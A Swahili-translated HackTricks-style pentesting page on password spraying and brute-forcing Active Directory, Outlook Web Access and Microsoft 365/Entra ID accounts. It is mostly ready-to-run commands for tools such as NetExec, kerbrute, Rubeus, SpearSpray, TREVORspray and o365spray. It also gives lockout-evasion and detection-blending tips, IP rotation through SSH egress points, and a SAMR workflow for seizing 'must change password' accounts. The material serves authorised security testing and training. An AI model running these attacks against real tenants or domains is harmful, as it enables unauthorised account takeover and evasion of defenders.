# <span class="translation-source-anchor" id="password-spraying--brute-force"></span>Kunyunyizia Nenosiri / Mashambulizi ya Nguvu Ghafi

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="password-spraying"></span>**Kunyunyizia Nenosiri**

Baada ya kupata **majina kadhaa halali ya watumiaji**, unaweza kujaribu **nywila za kawaida zaidi** (zingatia sera ya nywila ya mazingira) kwa kila mmoja wa watumiaji uliowagundua.\
Kwa **chaguo-msingi**, **urefu** **wa chini kabisa** wa **nenosiri** ni **7**.

Orodha za majina ya kawaida ya watumiaji zinaweza pia kusaidia: [https://github.com/insidetrust/statistically-likely-usernames](https://github.com/insidetrust/statistically-likely-usernames)

Kumbuka kwamba **unaweza kufungia baadhi ya akaunti ukijaribu nywila kadhaa zisizo sahihi** (kwa chaguo-msingi, zaidi ya 10).

### <span class="translation-source-anchor" id="pata-password-policy"></span><span class="translation-source-anchor" id="get-password-policy"></span>Pata sera ya nywila

Ikiwa una vitambulisho vya mtumiaji au shell kama mtumiaji wa kikoa, unaweza **kupata sera ya nywila kwa**:

```bash
# From Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol

enum4linux -u 'username' -p 'password' -P <IP>

rpcclient -U "" -N 10.10.10.10;
rpcclient $>querydominfo

ldapsearch -h 10.10.10.10 -x -b "DC=DOMAIN_NAME,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# From Windows
net accounts

(Get-DomainPolicy)."SystemAccess" #From powerview
```

### <span class="translation-source-anchor" id="exploitation-kutoka-linux-au-zote"></span><span class="translation-source-anchor" id="exploitation-from-linux-or-all"></span>Unyonyaji kutoka Linux (au zote)

- Kwa kutumia **crackmapexec:**

```bash
crackmapexec smb <IP> -u users.txt -p passwords.txt
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

- Kutumia **NetExec (CME successor)** kwa password spraying inayolenga malengo mahususi na yenye kelele ndogo kupitia SMB/WinRM:

```bash
# Optional: generate a hosts entry to ensure Kerberos FQDN resolution
netexec smb <DC_IP> --generate-hosts-file hosts && cat hosts /etc/hosts | sudo sponge /etc/hosts

# Spray a single candidate password against harvested users over SMB
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' \
  --continue-on-success --no-bruteforce --shares

# Validate a hit over WinRM (or use SMB exec methods)
netexec winrm <DC_FQDN> -u <username> -p 'Password123!' -x "whoami"

# Tip: sync your clock before Kerberos-based auth to avoid skew issues
sudo ntpdate <DC_FQDN>
```

- Kwa kutumia [**kerbrute**](https://github.com/ropnop/kerbrute) (Go)

```bash
# Password Spraying
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com [--dc 10.10.10.10] domain_users.txt Password123
# Brute-Force
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com [--dc 10.10.10.10] passwords.lst thoffman
```

- [**spray**](https://github.com/Greenwolf/Spray) _**(unaweza kubainisha idadi ya majaribio ili kuepuka kufungiwa kwa akaunti):**_<sup>[[3]](#references)</sup>

```bash
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>
```

- Kwa kutumia [**kerbrute**](https://github.com/TarlogicSecurity/kerbrute) (python) - HAIPEKEKEZWI, WAKATI MWINGINE HAIFANYI KAZI<sup>[[2]](#references)</sup>

```bash
python kerbrute.py -domain jurassic.park -users users.txt -passwords passwords.txt -outputfile jurassic_passwords.txt
python kerbrute.py -domain jurassic.park -users users.txt -password Password123 -outputfile jurassic_passwords.txt
```

- Kwa kutumia moduli ya `scanner/smb/smb_login` ya **Metasploit**:

![Kunyunyizia Nenosiri - Kuvunja kwa Nguvu: Kwa kutumia moduli ya scanner/smb/smb login ya Metasploit](<../../images/image (745).png>)

- Kwa kutumia **rpcclient**:<sup>[[6]](#references)</sup>

```bash
# https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 10.10.10.10 | grep Authority;
done
```

#### <span class="translation-source-anchor" id="from-windows"></span>Kutoka Windows

- Kwa kutumia toleo la [Rubeus](https://github.com/Zer1t0/Rubeus) lenye moduli ya brute:

```bash
# with a list of users
.\Rubeus.exe brute /users:<users_file> /passwords:<passwords_file> /domain:<domain_name> /outfile:<output_file>

# check passwords for all users in current domain
.\Rubeus.exe brute /passwords:<passwords_file> /outfile:<output_file>
```

- Kwa kutumia [**Invoke-DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray/blob/master/DomainPasswordSpray.ps1) (Kwa chaguo-msingi, inaweza kuzalisha watumiaji kutoka kwenye domain na kupata sera ya nenosiri kutoka kwenye domain, kisha kuweka kikomo cha majaribio kulingana nayo):<sup>[[4]](#references)</sup>

```bash
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

- Kwa kutumia [**Invoke-SprayEmptyPassword.ps1**](https://github.com/S3cur3Th1sSh1t/Creds/blob/master/PowershellScripts/Invoke-SprayEmptyPassword.ps1)

```
Invoke-SprayEmptyPassword
```

### <span class="translation-source-anchor" id="tambua-na-chukua-udhibiti-wa-akaunti-za-password-must-change-at-next-logon-samr"></span><span class="translation-source-anchor" id="identify-and-take-over-password-must-change-at-next-logon-accounts-samr"></span>Tambua na Uchukue Udhibiti wa Akaunti za "Password must change at next logon" (SAMR)

Mbinu yenye kelele kidogo ni kunyunyizia nywila isiyo na madhara/tupu na kunasa akaunti zinazorudisha STATUS_PASSWORD_MUST_CHANGE, hali inayoashiria kuwa nywila ililazimishwa kuisha muda wake na inaweza kubadilishwa bila kujua nywila ya zamani.<sup>[[9]](#references)[[10]](#references)</sup>

Mtiririko wa kazi:
- Orodhesha watumiaji (RID brute kupitia SAMR) ili kuunda orodha ya walengwa:

{{#ref}}
../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md
{{#endref}}

```bash
# NetExec (null/guest) + RID brute to harvest users
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt
```

- Tumia nywila tupu katika password spraying, kisha endelea na akaunti zilizopatikana ili kunasa akaunti zinazopaswa kubadilisha nywila wakati wa kuingia kunakofuata:

```bash
# Will show valid, lockout, and STATUS_PASSWORD_MUST_CHANGE among results
netexec smb <DC.FQDN> -u users.txt -p '' --continue-on-success
```

- Kwa kila hit, badilisha nenosiri kupitia SAMR kwa kutumia moduli ya NetExec (hakuna nenosiri la zamani linalohitajika wakati “must change” imewekwa):

```bash
# Strong complexity to satisfy policy
env NEWPASS='P@ssw0rd!2025#' ; \
netexec smb <DC.FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate and retrieve domain password policy with the new creds
netexec smb <DC.FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

Dokezo za kiutendaji:
- Hakikisha saa ya host yako imesawazishwa na ya DC kabla ya shughuli zinazotegemea Kerberos: `sudo ntpdate <dc_fqdn>`.
- Alama ya [+] bila (Pwn3d!) katika baadhi ya moduli (k.m., RDP/WinRM) inamaanisha kuwa taarifa za kuingia ni sahihi, lakini akaunti haina haki za kuingia kwa njia shirikishi.

## <span class="translation-source-anchor" id="brute-force"></span>Mashambulizi ya kubahatisha kwa nguvu

```bash
legba kerberos --target 127.0.0.1 --username admin --password wordlists/passwords.txt --kerberos-realm example.org
```

### <span class="translation-source-anchor" id="kerberos-pre-auth-spraying-yenye-kulenga-ldap-na-throttling-inayozingatia-pso-spearspray"></span><span class="translation-source-anchor" id="kerberos-pre-auth-spraying-with-ldap-targeting-and-pso-aware-throttling-spearspray"></span>Unyunyiziaji wa Kerberos kwa uthibitishaji wa awali, unaolenga LDAP na urekebishaji wa kasi kwa kuzingatia PSO (SpearSpray)

Unyunyiziaji unaotegemea uthibitishaji wa awali wa Kerberos hupunguza kelele ikilinganishwa na majaribio ya SMB/NTLM/LDAP bind na hulingana vyema zaidi na sera za kufunga akaunti za AD. SpearSpray huunganisha ulengaji unaoendeshwa na LDAP, injini ya mifumo, na uzingatiaji wa sera (sera ya kikoa + PSO + akiba ya badPwdCount) ili kunyunyizia kwa usahihi na usalama. Pia inaweza kuweka lebo kwa principals zilizoathiriwa katika Neo4j kwa ajili ya ufuatiliaji wa njia za BloodHound.<sup>[[1]](#references)</sup>

Mawazo muhimu:
- Ugunduzi wa watumiaji wa LDAP wenye paging na usaidizi wa LDAPS, kwa hiari ukitumia vichujio maalum vya LDAP.
- Sera ya kufunga akaunti za kikoa + uchujaji unaozingatia PSO ili kuacha akiba inayoweza kusanidiwa ya majaribio (kizingiti) na kuepuka kufunga akaunti za watumiaji.
- Uthibitishaji wa awali wa Kerberos kwa kutumia vifungo vya haraka vya gssapi (huunda 4768/4771 kwenye DC badala ya 4625).
- Uzalishaji wa nywila kwa kila mtumiaji unaotegemea mifumo, kwa kutumia vigeu kama majina na thamani za muda zinazotokana na pwdLastSet ya kila mtumiaji.
- Udhibiti wa kasi ya upitishaji kupitia nyuzi, jitter, na idadi ya juu ya maombi kwa sekunde.
- Uunganishaji wa hiari wa Neo4j ili kuashiria watumiaji waliomilikiwa kwa ajili ya BloodHound.

Matumizi ya msingi na ugunduzi:

```bash
# List available pattern variables
spearspray -l

# Basic run (LDAP bind over TCP/389)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# LDAPS (TCP/636)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local --ssl
```

Kulenga na udhibiti wa muundo:

```bash
# Custom LDAP filter (e.g., target specific OU/attributes)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Use separators/suffixes and an org token consumed by patterns via {separator}/{suffix}/{extra}
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -sep @-_ -suf !? -x ACME
```

Udhibiti wa kujificha na usalama:

```bash
# Control concurrency, add jitter, and cap request rate
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -t 5 -j 3,5 --max-rps 10

# Leave N attempts in reserve before lockout (default threshold: 2)
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -thr 2
```

Uongezaji wa taarifa za Neo4j/BloodHound:

```bash
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

Muhtasari wa mfumo wa ruwaza (patterns.txt):

```text
# Example templates consuming per-user attributes and temporal context
{name}{separator}{year}{suffix}
{month_en}{separator}{short_year}{suffix}
{season_en}{separator}{year}{suffix}
{samaccountname}
{extra}{separator}{year}{suffix}
```

Vigezo vinavyopatikana ni pamoja na:
- {name}, {samaccountname}
- Tarehe zinazohusiana na kila mtumiaji kutoka kwenye pwdLastSet (au whenCreated): {year}, {short_year}, {month_number}, {month_en}, {season_en}
- Vigezo saidizi vya uundaji na tokeni ya shirika: {separator}, {suffix}, {extra}

Vidokezo vya uendeshaji:

- Pendelea kuuliza PDC-emulator kwa kutumia -dc ili kusoma taarifa zenye mamlaka zaidi kuhusu badPwdCount na sera.
- Mipangilio upya ya badPwdCount huchochewa kwenye jaribio linalofuata baada ya kipindi cha uchunguzi; tumia kikomo na muda unaofaa ili ubaki salama.
- Majaribio ya Kerberos pre-auth huonekana kama 4768/4771 kwenye telemetry ya DC; tumia jitter na udhibiti wa kasi ili kuchanganyika na shughuli za kawaida.

> Kidokezo: Ukubwa wa ukurasa chaguo-msingi wa LDAP wa SpearSpray ni 200; urekebishe kwa kutumia -lps inapohitajika.

## <span class="translation-source-anchor" id="outlook-web-access"></span>Ufikiaji wa Wavuti wa Outlook

Kuna zana nyingi za **kunyunyizia nywila kwenye Outlook**.

- Kwa kutumia [MSF Owa_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_login/)
- kwa kutumia [MSF Owa_ews_login](https://www.rapid7.com/db/modules/auxiliary/scanner/http/owa_ews_login/)
- Kwa kutumia [Ruler](https://github.com/sensepost/ruler) (inaaminika!)<sup>[[5]](#references)</sup>
- Kwa kutumia [DomainPasswordSpray](https://github.com/dafthack/DomainPasswordSpray) (PowerShell)
- Kwa kutumia [MailSniper](https://github.com/dafthack/MailSniper) (PowerShell)

Ili kutumia yoyote kati ya zana hizi, unahitaji orodha ya watumiaji na nywila moja / orodha ndogo ya nywila za kujaribu kwa kunyunyizia.

```bash
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose
    [x] Failed: larsson:Summer2020
    [x] Failed: cube0x0:Summer2020
    [x] Failed: a.admin:Summer2020
    [x] Failed: c.cube:Summer2020
    [+] Success: s.svensson:Summer2020
```

## Microsoft 365 / Entra ID

Kwa kunyunyizia nenosiri kwenye wingu, kwanza tambua kama tenant ni **managed**, **federated**, au **hybrid**, kwa sababu endpoint na tabia ya kufungiwa zinaweza kutofautiana na AD ya ndani. Katika Microsoft Entra, **Smart Lockout** hubadilisha jinsi makisio yanayorudiwa yanavyotumia bajeti ya kufungiwa:<sup>[[7]](#references)</sup>

- Kurudia **nenosiri lilelile lisilo sahihi** hakuendelezi kuongeza kaunta ya kufungiwa, lakini kujaribu **chaguo mpya** hufanya hivyo.
- Maeneo **yanayofahamika** na **yasiyofahamika** yana kaunta **tofauti**.
- Tenant zinazotumia **pass-through authentication (PTA)** hazinufaiki na ufuatiliaji wa heshi ya nenosiri lisilo sahihi, kwa hiyo zichukulie zaidi kama malengo ya kawaida yanayoathiriwa na kufungiwa.

Kwa vitendo, nyunyizia **nenosiri moja kwa kila raundi**, acha muda wa kutosha kati ya raundi, na pendelea zana zinazoweza kugundua mtiririko halisi wa uthibitishaji wa tenant kabla ya kutuma makisio.

- Ukiwa na [**TREVORspray**](https://github.com/blacklanternsecurity/TREVORspray), unaweza kufanya upelelezi wa tenant, kugundua `token_endpoint`, kunyunyizia `msol`/`adfs`/`owa`/`okta`, na kuelekeza upya trafiki kupitia IP nyingi za kutoka:

```bash
# Enumerate tenant info, autodiscover, and the token endpoint
trevorspray --recon corp.com

# Spray against the discovered token endpoint with delay/jitter
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Round-robin between multiple SSH egress points
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --ssh root@1.2.3.4 root@4.3.2.1 --delay 5
```

- Ukiwa na [**Spray365**](https://github.com/MarkoH17/Spray365), unaweza kuunda mapema **mpango wa utekelezaji** unaoweza kuendelezwa tena, kubadilisha mpangilio wa uthibitishaji bila mpangilio maalum, na kuweka **muda wa chini wa kusubiri kwa kila mtumiaji** ili kuepuka kipindi cha kufungiwa kwa akaunti:

```bash
# Generate a plan with shuffled auth order and a per-user minimum delay
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 \
  -S -rUA

# Execute the plan and abort after observing several lockouts
python3 spray365.py spray -ep plan.s365 -l 5
```

- Ukiwa na [**o365spray**](https://github.com/0xZDH/o365spray), unaweza kuthibitisha tenant, kuorodhesha watumiaji kwa kutumia moduli kama `onedrive`, na kufanya spraying kupitia `oauth2` au `adfs` huku ukidumisha **jaribio moja kwa kila mtumiaji** kwa kila kipindi cha kufungiwa. Ikiwa tayari una FireProx API, ipitishe kwa kutumia `--proxy-url` ili kusambaza anwani za IP za chanzo:

```bash
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

Mbinu za hivi karibuni za waendeshaji zimeelekea pia kwenye **unyunyiziaji uliosambazwa kupitia wingu**. [**TeamFiltration**](https://github.com/Flangvik/TeamFiltration) inasaidia vipindi vya muda, kuchanganya mpangilio wa nywila, unyunyiziaji wa ADFS/M365, na uhamishaji wa data nje kiotomatiki baada ya uthibitishaji. Matumizi mabaya ya hivi karibuni katika matukio halisi yalitumia pia **API ya Microsoft Teams** kuorodhesha akaunti na **kubadilisha maeneo ya AWS** ili kusambaza mawimbi ya unyunyiziaji katika maeneo mengi ya kijiografia ya vyanzo.<sup>[[8]](#references)</sup>

## Google

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)

## Okta

- [https://github.com/ustayready/CredKing/blob/master/credking.py](https://github.com/ustayready/CredKing/blob/master/credking.py)
- [https://github.com/Rhynorater/Okta-Password-Sprayer](https://github.com/Rhynorater/Okta-Password-Sprayer)
- [https://github.com/knavesec/CredMaster](https://github.com/knavesec/CredMaster)

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [SpearSpray – Boresha unyunyiziaji wa nywila za Active Directory kwa kutumia taarifa za watumiaji](https://github.com/sikumy/spearspray)
- [2] [TarlogicSecurity/kerbrute – Kufanya bruteforce ya Kerberos kwa kutumia Impacket (Python)](https://github.com/TarlogicSecurity/kerbrute)
- [3] [Spray – Zana ya kunyunyizia nywila kwa kutumia vitambulisho vya Active Directory](https://github.com/Greenwolf/Spray)
- [4] [Unyunyiziaji wa nywila za Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/active-directory-password-spraying)
- [5] [Kunyunyizia nywila za Outlook Web Access: Shell ya mbali](https://www.ired.team/offensive-security/initial-access/password-spraying-outlook-web-access-remote-shell)
- [6] [Unyunyiziaji wa nywila na mambo mengine ya kufurahisha kwa kutumia RPCCLIENT](https://www.blackhillsinfosec.com/?p=5296)
- [7] [Kufunga akaunti kwa busara katika Microsoft Entra](https://learn.microsoft.com/en-us/entra/identity/authentication/howto-password-smart-lockout)
- [8] [Proofpoint: Washambuliaji waanzisha TeamFiltration: Kampeni ya kutwaa akaunti](https://www.proofpoint.com/us/blog/threat-insight/attackers-unleash-teamfiltration-account-takeover-campaign)
- [9] [HTB Sendai – 0xdf: kutoka unyunyiziaji hadi gMSA hadi DA/SYSTEM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [10] [HTB: Baby — LDAP isiyojulikana → Unyunyiziaji wa nywila → SeBackupPrivilege → Msimamizi wa kikoa](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)

{{#include ../../banners/hacktricks-training.md}}
